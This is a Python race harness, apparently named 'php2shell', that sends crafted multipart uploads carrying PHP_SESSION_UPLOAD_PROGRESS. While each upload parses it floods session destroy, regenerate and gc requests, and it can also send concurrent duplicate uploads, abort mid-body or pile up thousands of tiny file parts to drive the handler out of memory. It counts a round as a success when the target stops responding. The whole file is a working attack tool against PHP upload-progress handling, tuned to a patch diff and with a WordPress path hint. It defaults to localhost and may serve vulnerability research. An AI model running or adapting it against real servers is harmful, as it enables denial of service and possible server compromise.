#!/usr/bin/env python3
"""php2shell race harness — multipart upload + concurrent disturbances.

Disturbance modes (composable; aimed precisely once the official diff is out):
  destroy    GET ?a=destroy        in a loop while the upload parses
  regenerate GET ?a=regenerate     in a loop (deletes the old session store)
  gc         GET ?a=gc             in a loop
  double     second upload on the same session (concurrent write)
  abort      client disconnects mid-request (partial body)

The race window is the rfc1867 parse loop (php-fpm buffers the request body),
so the harness sends the full body at once and stretches the parse with --parts
small form fields (bodies stay under post_max_size, 8M by default).

Local target only (127.0.0.1).
"""
import argparse
import http.client
import sys
import threading
import time

BOUNDARY = "----php2shellboundary"


def build_body(key, total_kb, parts, file_parts=False):
    head = (
        f"--{BOUNDARY}\r\n"
        f'Content-Disposition: form-data; name="PHPSESSID"\r\n\r\n'
        f"{key}\r\n"
        f"--{BOUNDARY}\r\n"
        f'Content-Disposition: form-data; name="PHP_SESSION_UPLOAD_PROGRESS"\r\n\r\n'
        f"{key}\r\n"
    ).encode()
    if file_parts:
        # OOM vector from the official fix tests: thousands of small FILE parts —
        # the progress files[] array grows per part and the session is re-encoded
        # on every update, driving the handler into the memory_limit mid-parse.
        filler = b"".join(
            (
                f"--{BOUNDARY}\r\n"
                f'Content-Disposition: form-data; name="u{i}"; filename="f{i}.txt"\r\n'
                f"Content-Type: text/plain\r\n\r\n"
            ).encode()
            + b"xxxxxxxx" + b"\r\n"
            for i in range(parts)
        )
        return head + filler + f"--{BOUNDARY}--\r\n".encode()
    filler = b"".join(
        (
            f"--{BOUNDARY}\r\n"
            f'Content-Disposition: form-data; name="p{i}"\r\n\r\n'
        ).encode()
        + b"B" * 512 + b"\r\n"
        for i in range(parts)
    )
    file_head = (
        f"--{BOUNDARY}\r\n"
        f'Content-Disposition: form-data; name="f"; filename="a.bin"\r\n'
        f"Content-Type: application/octet-stream\r\n\r\n"
    ).encode()
    tail = f"\r\n--{BOUNDARY}--\r\n".encode()
    return head + filler + file_head + b"A" * (total_kb * 1024) + tail


def slow_upload(host, port, sess_id, key, total_kb, parts, abort_at, log, path,
                file_parts=False):
    body = build_body(key, total_kb, parts, file_parts)
    try:
        c = http.client.HTTPConnection(host, port, timeout=30)
        if abort_at:
            limit = int(len(body) * abort_at)
            c.request("POST", path, body=body[:limit],
                      headers={"Cookie": f"PHPSESSID={sess_id}",
                               "Content-Type": f"multipart/form-data; boundary={BOUNDARY}",
                               "Content-Length": str(len(body))})
            c.close()
            log(f"[upload] aborted after {limit // 1024} KB of {len(body) // 1024} KB")
            return "aborted"
        c.request("POST", path, body=body,
                  headers={"Cookie": f"PHPSESSID={sess_id}",
                           "Content-Type": f"multipart/form-data; boundary={BOUNDARY}"})
        r = c.getresponse()
        r.read()
        c.close()
        log(f"[upload] done: HTTP {r.status}")
        return "done"
    except Exception as e:
        log(f"[upload] ERROR: {e}")
        return "error"


def double_upload(host, port, sess_id, key, total_kb, parts, log, path,
                  file_parts=False):
    time.sleep(0.05)
    return slow_upload(host, port, sess_id, key + "-2", total_kb // 2, parts,
                       0, log, path, file_parts)


def racer(host, port, sess_id, action, interval, stop, log):
    n = 0
    for _ in range(50000):   # hard cap: never outlive the round
        if stop.is_set():
            break
        try:
            c = http.client.HTTPConnection(host, port, timeout=5)
            c.request("GET", f"/index.php?a={action}",
                      headers={"Cookie": f"PHPSESSID={sess_id}"})
            r = c.getresponse()
            r.read()
            c.close()
            n += 1
        except Exception as e:
            log(f"[racer:{action}] ERROR: {e}")
            return
        time.sleep(interval)
    log(f"[racer:{action}] {n} requests sent")


def probe(host, port):
    try:
        c = http.client.HTTPConnection(host, port, timeout=5)
        c.request("GET", "/")
        r = c.getresponse()
        r.read()
        c.close()
        return True
    except Exception:
        return False


def run_round(host, port, sess_id, key, args, log):
    stop = threading.Event()
    uploads = []
    racers = []

    if "abort" in args.modes:
        slow_upload(host, port, sess_id, key, args.total_kb,
                    args.parts, args.abort_at, log, args.path, args.file_parts)
        return

    uploads.append(threading.Thread(target=slow_upload,
                                    args=(host, port, sess_id, key, args.total_kb,
                                          args.parts, 0, log, args.path, args.file_parts)))
    uploads[-1].start()

    if "double" in args.modes:
        uploads.append(threading.Thread(target=double_upload,
                                        args=(host, port, sess_id, key, args.total_kb,
                                              args.parts, log, args.path, args.file_parts)))
        uploads[-1].start()

    for m in ("destroy", "regenerate", "gc"):
        if m in args.modes:
            racers.append(threading.Thread(target=racer,
                                           args=(host, port, sess_id, m,
                                                 args.racer_interval, stop, log)))
            racers[-1].start()

    for t in uploads:      # wait for the upload(s) only
        t.join()
    stop.set()             # racers may stop now
    for t in racers:
        t.join()


def main():
    p = argparse.ArgumentParser()
    p.add_argument("--host", default="127.0.0.1")
    p.add_argument("--port", type=int, default=8899)
    p.add_argument("--path", default="/index.php",
                   help="upload target path (e.g. /wp-login.php for the WordPress demo)")
    p.add_argument("--modes", default="destroy",
                   help="comma-separated modes: destroy,regenerate,gc,double,abort")
    p.add_argument("--total-kb", type=int, default=3072)
    p.add_argument("--parts", type=int, default=0,
                   help="number of small multipart fields (inflates the parse window; "
                        "keep total body under post_max_size, 8M by default)")
    p.add_argument("--racer-interval", type=float, default=0.001)
    p.add_argument("--rounds", type=int, default=20)
    p.add_argument("--abort-at", type=float, default=0.5,
                   help="fraction of the body at which the abort mode cuts")
    p.add_argument("--file-parts", action="store_true",
                   help="parts are small FILE parts (OOM vector from the official fix tests)")
    args = p.parse_args()

    modes = [m.strip() for m in args.modes.split(",") if m.strip()]
    unknown = set(modes) - {"destroy", "regenerate", "gc", "double", "abort"}
    if unknown:
        sys.exit(f"unknown modes: {unknown}")
    args.modes = modes

    t0 = time.strftime("%H:%M:%S")
    print(f"=== php2shell harness @ {t0} — target {args.host}:{args.port} modes={modes} "
          f"rounds={args.rounds} ===", flush=True)
    failures = 0

    for r in range(args.rounds):
        if not probe(args.host, args.port):
            print(f"[round {r}] target already down — stop")
            failures += 1
            break
        sess_id = f"php2shell{r:023d}"
        key = f"race{r}"
        run_round(args.host, args.port, sess_id, key, args,
                  lambda m, r=r: print(f"[round {r}] {m}", flush=True))
        if not probe(args.host, args.port):
            failures += 1
            print(f"[round {r}] !!! TARGET STOPPED RESPONDING after mode={modes} !!!",
                  flush=True)
            break
        time.sleep(0.05)

    print(f"=== done — rounds={args.rounds} failures={failures} ===", flush=True)
    sys.exit(1 if failures else 0)


if __name__ == "__main__":
    main()
